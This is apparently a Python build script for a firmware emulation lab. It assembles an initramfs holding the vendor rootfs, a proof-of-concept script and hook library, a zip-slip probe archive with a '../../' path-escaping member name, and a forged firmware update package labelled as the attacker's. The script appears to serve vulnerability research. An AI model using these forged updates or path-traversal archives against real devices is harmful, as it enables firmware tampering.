#!/usr/bin/env python3
"""Build the guest initramfs (newc cpio) for the Mini-4S emulation lab.

Content = the firmware's own initramfs rootfs (bin/, sbin/, usr/, lib/, etc/ with the vendor
/init, /etc/inittab, /etc/init.d/rcS) + lab additions:
  dev/console, dev/null
  lab/hook.so, lab/poc.sh, lab/slip.zip, lab/appmain.genuine
  mnt/   boot-partition stand-in: the six files exactly as an installed update leaves them
         ([payload][u32 len][8-byte version]), the genuine F9_sw_D19.bin and res.zip
  media/ "USB stick" stand-in holding Update.zip (forged container + res.zip)
  tmp/ (1777), proc/, sys/
Python stdlib only.
usage: build_cpio.py <x-dir> <hook.so> <poc.sh> <out.cpio>
  <x-dir> = directory made by unpack_fw.py, plus forge/F9_sw_D19.bin made by forge_update.py
"""
import sys, os, stat, struct, zipfile, io, hashlib

x, hook, poc, dest = sys.argv[1:5]
buf = bytearray()
ino = 20000


def add(name, mode, data=b'', dev=(0, 0)):
    global ino
    ino += 1
    n = name.encode() + b'\0'
    vals = (ino, mode, 0, 0, 1, 0, len(data), 0, 1, dev[0], dev[1], len(n), 0)
    buf.extend(b'070701' + b''.join(b'%08x' % i for i in vals) + n)
    buf.extend(bytes(-len(buf) % 4)); buf.extend(data); buf.extend(bytes(-len(buf) % 4))


def sections(path):
    b = open(path, 'rb').read()
    off, out = 0x38, {}
    for name in ['boot.bin', 'image.bin', 'f9chip.bin', 'linuxcom', 'appmain', 'Default.par']:
        (total,) = struct.unpack_from('<I', b, off)
        out[name] = b[off + 4: off + 4 + total]          # payload + 12-byte trailer
        off += 4 + total
    assert off == len(b)
    return out


root = os.path.join(x, 'rootfs')
for dp, dns, fns in os.walk(root):
    for d in sorted(dns):
        p = os.path.join(dp, d); rel = os.path.relpath(p, root)
        add(rel, stat.S_IFDIR | (0o1777 if rel == 'tmp' else 0o755))
    for f in sorted(fns):
        p = os.path.join(dp, f); rel = os.path.relpath(p, root)
        if os.path.islink(p):
            add(rel, stat.S_IFLNK | 0o777, os.readlink(p).encode())
        else:
            add(rel, stat.S_IFREG | (os.stat(p).st_mode & 0o7777), open(p, 'rb').read())
add('dev/console', stat.S_IFCHR | 0o600, dev=(5, 1))
add('dev/null', stat.S_IFCHR | 0o666, dev=(1, 3))
add('proc', stat.S_IFDIR | 0o555); add('sys', stat.S_IFDIR | 0o555)
add('lab', stat.S_IFDIR | 0o755)
add('lab/hook.so', stat.S_IFREG | 0o755, open(hook, 'rb').read())
add('lab/poc.sh', stat.S_IFREG | 0o755, open(poc, 'rb').read())
cur = sections(os.path.join(x, 'pkg', 'F9_sw_D19.bin'))
add('lab/appmain.genuine', stat.S_IFREG | 0o755, cur['appmain'])
# busybox unzip path-handling probe: one member whose name escapes the -d directory
s = io.BytesIO()
with zipfile.ZipFile(s, 'w', zipfile.ZIP_DEFLATED) as zz:
    zz.writestr('../../lab/ZIPSLIP_PROBE', b'zip-slip probe\n')
add('lab/slip.zip', stat.S_IFREG | 0o644, s.getvalue())
# boot partition (/dev/mmcblk0p1, vfat, mounted on /mnt by rcS)
add('mnt', stat.S_IFDIR | 0o755)
for name in ['boot.bin', 'image.bin', 'f9chip.bin', 'linuxcom', 'appmain']:
    add('mnt/' + name, stat.S_IFREG | (0o755 if name in ('linuxcom', 'appmain') else 0o644), cur[name])
add('mnt/usr', stat.S_IFDIR | 0o755)
add('mnt/usr/Default.par', stat.S_IFREG | 0o644, cur['Default.par'])
add('mnt/F9_sw_D19.bin', stat.S_IFREG | 0o644, open(os.path.join(x, 'pkg', 'F9_sw_D19.bin'), 'rb').read())
add('mnt/res.zip', stat.S_IFREG | 0o644, open(os.path.join(x, 'pkg', 'res.zip'), 'rb').read())
# USB stick (/dev/sda1, vfat, mounted on /media by btnConfirm_Click): the attacker's Update.zip
forged = open(os.path.join(x, 'forge', 'F9_sw_D19.bin'), 'rb').read()
add('lab/F9_sw_D19.appmain_only.bin', stat.S_IFREG | 0o644, open(os.path.join(x, 'forge', 'F9_sw_D19.appmain.bin'), 'rb').read())
u = io.BytesIO()
with zipfile.ZipFile(u, 'w', zipfile.ZIP_DEFLATED) as zz:
    zz.writestr('F9_sw_D19.bin', forged)
    zz.writestr('res.zip', open(os.path.join(x, 'pkg', 'res.zip'), 'rb').read())
add('media', stat.S_IFDIR | 0o755)
add('media/Update.zip', stat.S_IFREG | 0o644, u.getvalue())
add('TRAILER!!!', 0)
buf.extend(bytes(-len(buf) % 512))
open(dest, 'wb').write(buf)
print('guest cpio %s: %d bytes; forged F9_sw_D19.bin sha256=%s; Update.zip %d bytes' % (
    dest, len(buf), hashlib.sha256(forged).hexdigest(), len(u.getvalue())))
